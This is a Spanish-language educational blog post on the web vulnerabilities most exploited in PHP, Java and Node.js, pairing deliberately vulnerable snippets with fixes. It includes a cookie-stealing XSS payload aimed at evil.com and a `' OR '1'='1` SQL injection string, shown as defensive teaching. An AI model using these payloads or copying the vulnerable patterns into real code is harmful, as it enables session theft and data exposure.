---
title: "Vulnerabilidades Más Explotadas en 2026: PHP, Java y Node.js"
author: "Tristan Javier Cruz"
pubDatetime: 2026-11-27T17:00:00Z
slug: "vulnerabilidades-php-java-nodejs-2026"
featured: false
draft: false
tags:
  - ciberseguridad
  - php
  - java
  - nodejs
description: "SQL Injection, XSS, deserialización insegura, JWT mal configurado y dependencias vulnerables: código vulnerable real, su corrección, y por qué cada falla ocurre, en PHP, Java y Node.js."
---

> Este artículo tiene fines educativos y defensivos: el objetivo es que reconozcas estos patrones en **tu propio código** y los corrijas antes de que alguien más los encuentre por ti.

La inmensa mayoría de los incidentes de seguridad en producción no son ataques sofisticados de día cero: son errores conocidos desde hace décadas, documentados en el [OWASP Top 10](https://owasp.org/www-project-top-ten/), que simplemente nadie corrigió a tiempo.

![Defensa en profundidad: validar entrada, consulta parametrizada, codificar salida](./assets/defensa-en-profundidad.svg)

## 1. SQL Injection: la abuela de todas las vulnerabilidades

```php
<?php
// VULNERABLE: el input del usuario se concatena directamente en el SQL
$usuario = $_GET['usuario'];
$query = "SELECT * FROM usuarios WHERE nombre = '$usuario'";
$resultado = mysqli_query($conexion, $query);

// Un atacante envía: usuario = ' OR '1'='1
// La consulta final se convierte en:
// SELECT * FROM usuarios WHERE nombre = '' OR '1'='1'
// -> devuelve TODOS los usuarios, incluyendo contraseñas hasheadas
?>
```

```php
<?php
// CORREGIDO: sentencias preparadas con parámetros vinculados
$stmt = $conexion->prepare("SELECT * FROM usuarios WHERE nombre = ?");
$stmt->bind_param("s", $usuario);
$stmt->execute();
$resultado = $stmt->get_result();
?>
```

**Por qué funciona la corrección:** con una sentencia preparada, el motor de base de datos compila la consulta y el parámetro **por separado**. El valor de `$usuario` nunca se interpreta como código SQL, sin importar qué caracteres contenga — queda tratado siempre como un dato literal.

```javascript
// Node.js: el mismo error con un ORM mal usado
const resultado = await db.query(`SELECT * FROM usuarios WHERE id = ${req.params.id}`); // VULNERABLE

// Corregido: parámetros vinculados (pg, mysql2, Prisma, etc. lo soportan nativamente)
const resultado = await db.query("SELECT * FROM usuarios WHERE id = $1", [req.params.id]);
```

## 2. Cross-Site Scripting (XSS)

```php
<?php
// VULNERABLE: el comentario del usuario se imprime tal cual
echo "<div class='comentario'>" . $_POST['comentario'] . "</div>";

// Un atacante envía: <script>fetch('https://evil.com?cookie='+document.cookie)</script>
// Ese script se ejecuta en el navegador de CUALQUIER usuario que vea el comentario
?>
```

```php
<?php
// CORREGIDO: codificar antes de imprimir en HTML
echo "<div class='comentario'>" . htmlspecialchars($_POST['comentario'], ENT_QUOTES, 'UTF-8') . "</div>";
?>
```

En Java (JSP) y en frameworks modernos de JavaScript (React, Vue), el escapado de HTML ocurre **por defecto** al interpolar variables — lo cual es justo la razón por la que existe la trampa opuesta:

```jsx
// React escapa automáticamente esto — es seguro:
<div>{comentarioDelUsuario}</div>

// Pero esto desactiva esa protección a propósito — EVÍTALO con contenido de usuario:
<div dangerouslySetInnerHTML={{ __html: comentarioDelUsuario }} /> // VULNERABLE si el contenido no está saneado
```

> **Regla práctica:** si ves `dangerouslySetInnerHTML`, `v-html`, o un `echo`/`print` sin función de escape en PHP, es momento de preguntar de dónde viene ese contenido. Si viene de un usuario, necesita sanearse con una librería como [DOMPurify](https://github.com/cure53/DOMPurify) antes de insertarse como HTML crudo.

## 3. Deserialización insegura (especialmente grave en Java)

```java
// VULNERABLE: deserializar un objeto que viene de una fuente no confiable
ObjectInputStream ois = new ObjectInputStream(socket.getInputStream());
Object objeto = ois.readObject(); // puede ejecutar código arbitrario durante la deserialización
```

Esta clase de vulnerabilidad causó algunas de las brechas más grandes de la última década en aplicaciones Java empresariales (ej. ataques basados en *gadget chains* de librerías como Apache Commons Collections). El problema es que `readObject()` puede invocar métodos arbitrarios durante la reconstrucción del objeto, y si alguna clase en el classpath tiene un efecto secundario peligroso, un atacante puede encadenarlas para ejecutar comandos del sistema.

**Mitigación real:**

- Evita deserializar objetos Java nativos desde fuentes externas; usa formatos de datos simples (JSON) con parsers que no ejecuten código (Jackson, Gson).
- Si no tienes alternativa, usa una lista blanca de clases permitidas (`ObjectInputFilter` desde Java 9+).

```php
<?php
// PHP tiene su propio equivalente: unserialize() sobre datos de usuario
$datos = unserialize($_COOKIE['sesion']); // VULNERABLE a "PHP Object Injection"

// Corregido: usa un formato de datos sin ejecución de código
$datos = json_decode($_COOKIE['sesion'], true);
?>
```

## 4. JWT mal configurado

```javascript
// VULNERABLE: aceptar el algoritmo que el propio token dice tener
const payload = jwt.decode(token); // decode() NO verifica la firma, solo la lee

// También vulnerable: no restringir qué algoritmos acepta el verificador
jwt.verify(token, secretoOClavePublica); // si no restringes 'algorithms', un atacante
                                          // puede forzar alg: "none" en algunas librerías viejas
```

```javascript
// CORREGIDO: siempre usar verify() (no decode()) y restringir el algoritmo explícitamente
const payload = jwt.verify(token, process.env.JWT_SECRET, {
  algorithms: ["HS256"], // rechaza cualquier otro algoritmo, incluido "none"
});
```

**Por qué importa:** el ataque clásico `alg: none` consiste en modificar el header del JWT para declarar que no hay firma, y algunas implementaciones antiguas lo aceptaban sin validar nada. Restringir explícitamente los algoritmos permitidos elimina esa clase de bypass por completo.

## 5. Dependencias vulnerables (supply chain)

En 2026, la mayoría del código que corre en producción **no lo escribiste tú** — son paquetes de `npm`, `composer` o `maven`. Una vulnerabilidad en una dependencia de tercer nivel afecta a tu aplicación igual que si la hubieras escrito tú mismo.

```bash
# Node.js — auditoría de dependencias
npm audit
npm audit fix

# PHP — equivalente con Composer
composer audit

# Java — con el plugin de OWASP Dependency-Check en Maven
mvn org.owasp:dependency-check-maven:check
```

```bash
# Archivos que nunca deben subirse al repositorio en ningún stack
.env
*.pem
*.key
id_rsa
composer.lock.bak
```

> **Buena práctica:** fija versiones exactas en tu lockfile (`package-lock.json`, `composer.lock`), activa Dependabot o Renovate para recibir alertas automáticas de parches de seguridad, y nunca instales paquetes con `--force` o `--legacy-peer-deps` sin revisar qué conflicto estás ignorando.

## Tabla resumen: vulnerabilidad más crítica por stack

| Lenguaje/Runtime | Vulnerabilidad más común en 2026 | Mitigación principal |
|---|---|---|
| **PHP** | SQL Injection y PHP Object Injection en apps legacy sin framework | Sentencias preparadas (PDO/mysqli), `json_decode` en vez de `unserialize` |
| **Java** | Deserialización insegura y dependencias desactualizadas (Log4Shell sigue siendo el ejemplo de referencia) | Evitar deserialización nativa, auditoría de dependencias con OWASP Dependency-Check |
| **Node.js** | Inyección vía plantillas/consultas dinámicas, JWT mal validado, prototype pollution | Parámetros vinculados, `jwt.verify` con `algorithms` explícito, `Object.freeze` en objetos de configuración |

## Recursos oficiales

- [OWASP Top 10](https://owasp.org/www-project-top-ten/) — las 10 categorías de riesgo más críticas en aplicaciones web, actualizadas periódicamente.
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/) — guías prácticas y específicas por vulnerabilidad.
- [PHP: Manual de Seguridad](https://www.php.net/manual/es/security.php)
- [Node.js Security Best Practices](https://nodejs.org/en/learn/getting-started/security-best-practices)

Con esto se cierra el recorrido completo: desde pensar en lógica, pasar por objetos, estructuras de datos, algoritmos, bases de datos, la nube, arquitectura, móvil, IA, y finalmente seguridad — las piezas que, combinadas, forman a un ingeniero de software completo. Puedes ver el resto de artículos en la sección de [Posts](/posts/) o volver al [inicio](/).
